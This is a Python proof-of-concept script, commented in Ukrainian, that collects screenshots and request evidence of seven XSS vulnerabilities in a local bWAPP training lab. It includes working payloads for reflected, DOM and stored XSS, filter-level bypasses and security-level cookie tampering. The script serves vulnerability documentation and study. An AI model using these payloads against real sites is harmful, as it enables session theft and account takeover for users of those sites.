"""Доказ експлуатованості XSS у bWAPP (тільки локальний стенд 127.0.0.1).

Для кожної вразливості скрипт:
  1) відправляє запит із payload і зберігає запит + фрагмент відповіді (.txt);
  2) відкриває сторінку в headless Chrome, ловить виклик alert()
     і робить знімок екрана (.png). Червону плашку зверху додає сам скрипт,
     щоб на знімку було видно, що alert() справді виконався.

Запуск:  python3 poc/collect_evidence.py --out evidence/before
Змінні:  BWAPP_URL (типово http://127.0.0.1:8080), CHROME (шлях до браузера)
"""
import argparse
import json
import os
import re
import sys
from pathlib import Path

import requests
from playwright.sync_api import sync_playwright

BASE = os.environ.get("BWAPP_URL", "http://127.0.0.1:8080").rstrip("/")
CHROME = os.environ.get("CHROME", "/usr/bin/google-chrome")

# id, назва, рівень (cookie security_level), як відтворити
CASES = [
    {
        "id": "V1", "name": "Reflected XSS (GET) — xss_get.php", "level": "0",
        "method": "GET", "path": "/xss_get.php",
        "params": {"firstname": "<script>alert('V1 '+document.cookie)</script>",
                   "lastname": "x", "form": "submit"},
        "marker": "<script>alert('V1",
    },
    {
        "id": "V2", "name": "Reflected XSS (POST) — xss_post.php", "level": "1",
        "method": "POST", "path": "/xss_post.php",
        "data": {"firstname": "<img src=x onerror=alert(document.cookie)>",
                 "lastname": "x", "form": "submit"},
        "marker": "<img src=x onerror=alert(document.cookie)>",
    },
    {
        "id": "V3", "name": "Reflected XSS (PHP_SELF) — xss_php_self.php", "level": "0",
        "method": "GET",
        "path": "/xss_php_self.php/%22%3E%3Cscript%3Ealert(%27V3%27)%3C/script%3E",
        "params": {}, "marker": "\"><script>alert('V3')</script>",
    },
    {
        "id": "V4", "name": "Reflected/DOM XSS у JSON (обхід рівня high) — xss_json.php",
        "level": "2", "method": "GET", "path": "/xss_json.php",
        "params": {"title": r"\u003cimg src=x onerror=alert(document.cookie)\u003e",
                   "action": "search"},
        "marker": r"\u003cimg src=x onerror=alert(document.cookie)\u003e",
    },
    {
        "id": "V5", "name": "DOM XSS через eval() (обхід рівня medium) — xss_eval.php",
        "level": "1", "method": "GET", "path": "/xss_eval.php",
        "params": {"date": "alert(document.cookie)"},
        "marker": "document.write(alert(document.cookie))",
    },
    {
        "id": "V6", "name": "Stored XSS (блог) — xss_stored_1.php", "level": "1",
        "method": "POST", "path": "/xss_stored_1.php",
        "data": {"entry": "<script>alert(document.domain)</script>", "blog": "submit",
                 "entry_add": ""},
        "view": "/xss_stored_1.php",
        "marker": "<script>alert(document.domain)</script>",
    },
    {
        "id": "V7", "name": "Stored XSS через User-Agent — xss_stored_4.php", "level": "0",
        "method": "GET", "path": "/xss_stored_4.php", "params": {},
        "headers": {"User-Agent": "<img src=x onerror=alert('V7_UA')>"},
        "view": "/xss_stored_4.php",
        "marker": "<img src=x onerror=alert('V7_UA')>",
    },
]


def login(level: str) -> requests.Session:
    s = requests.Session()
    s.post(f"{BASE}/login.php", data={"login": "bee", "password": "bug",
                                      "security_level": level, "form": "submit"})
    # рівень захисту зберігається в cookie, яку клієнт може змінити сам
    s.cookies.set("security_level", level, domain="127.0.0.1", path="/")
    return s


def send(s: requests.Session, c: dict) -> requests.Response:
    url = BASE + c["path"]
    h = c.get("headers", {})
    if c["method"] == "POST":
        return s.post(url, data=c.get("data"), headers=h)
    return s.get(url, params=c.get("params"), headers=h)


def excerpt(text: str, marker: str, width: int = 160) -> str:
    i = text.find(marker)
    if i < 0:
        return "(payload у відповіді в сирому вигляді НЕ знайдено)"
    a, b = max(0, i - width // 2), min(len(text), i + len(marker) + width // 2)
    return re.sub(r"\s+", " ", text[a:b]).strip()


def run(out: Path) -> dict:
    out.mkdir(parents=True, exist_ok=True)
    results = {}
    with sync_playwright() as p:
        browser = p.chromium.launch(executable_path=CHROME, args=["--no-sandbox", "--no-proxy-server"])
        for c in CASES:
            s = login(c["level"])
            r = send(s, c)
            body = r.text
            if c.get("view"):
                body = s.get(BASE + c["view"]).text
            found = c["marker"] in body or c.get("marker_alt", "\0") in body

            # браузер з тією ж сесією
            ctx = browser.new_context(viewport={"width": 1100, "height": 650},
                                      user_agent=c.get("headers", {}).get("User-Agent"))
            ctx.add_cookies([{"name": k, "value": v, "domain": "127.0.0.1", "path": "/"}
                             for k, v in s.cookies.get_dict().items()])
            page = ctx.new_page()
            alerts = []
            page.on("dialog", lambda d: (alerts.append(d.message), d.accept()))
            if c["method"] == "POST" and not c.get("view"):
                # відправляємо форму з браузера
                page.goto(BASE + c["path"])
                page.evaluate(
                    """([url, data]) => { const f=document.createElement('form');
                    f.method='POST'; f.action=url;
                    for (const [k,v] of Object.entries(data)) {
                      const i=document.createElement('input'); i.type='hidden';
                      i.name=k; i.value=v; f.appendChild(i);}
                    document.body.appendChild(f); f.submit(); }""",
                    [BASE + c["path"], c["data"]])
                page.wait_for_load_state("load")
            elif c.get("view"):
                page.goto(BASE + c["view"])
            else:
                q = requests.Request("GET", BASE + c["path"], params=c.get("params")).prepare()
                page.goto(q.url)
            page.wait_for_timeout(700)
            executed = len(alerts) > 0
            banner = (f"alert() ВИКОНАНО: {alerts[0]}" if executed
                      else "alert() не виконано — payload знешкоджено")
            color = "#c00" if executed else "#070"
            page.evaluate(
                """([t,c]) => { const d=document.createElement('div');
                d.textContent=t; d.style.cssText='position:fixed;top:0;left:0;right:0;'+
                'z-index:99999;padding:10px;font:bold 18px sans-serif;color:#fff;background:'+c;
                document.body.appendChild(d); }""", [banner, color])
            page.screenshot(path=str(out / f"{c['id']}.png"))
            ctx.close()

            req_line = f"{c['method']} {c['path']}"
            if c.get("params"):
                req_line += "?" + requests.models.RequestEncodingMixin._encode_params(c["params"])
            txt = [
                f"# {c['id']} — {c['name']}",
                f"Cookie: security_level={c['level']}; PHPSESSID=<сесія bee>",
                f"Запит: {req_line}",
            ]
            if c.get("data"):
                txt.append("Тіло: " + json.dumps(c["data"], ensure_ascii=False))
            if c.get("headers"):
                txt.append("Заголовки: " + json.dumps(c["headers"], ensure_ascii=False))
            txt += [f"HTTP {r.status_code}",
                    "Фрагмент відповіді: " + excerpt(body, c["marker"] if c["marker"] in body
                                                       else c.get("marker_alt", c["marker"])),
                    f"Payload у відповіді без кодування: {'ТАК' if found else 'НІ'}",
                    f"alert() у браузері: {'ТАК — ' + alerts[0] if executed else 'НІ'}"]
            (out / f"{c['id']}.txt").write_text("\n".join(txt) + "\n", encoding="utf-8")
            results[c["id"]] = {"raw_in_response": found, "alert": executed,
                                "alert_message": alerts[0] if alerts else None}
            print(c["id"], results[c["id"]])
        browser.close()
    (out / "results.json").write_text(json.dumps(results, ensure_ascii=False, indent=2),
                                      encoding="utf-8")
    return results


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="evidence/latest")
    run(Path(ap.parse_args().out))
    sys.exit(0)
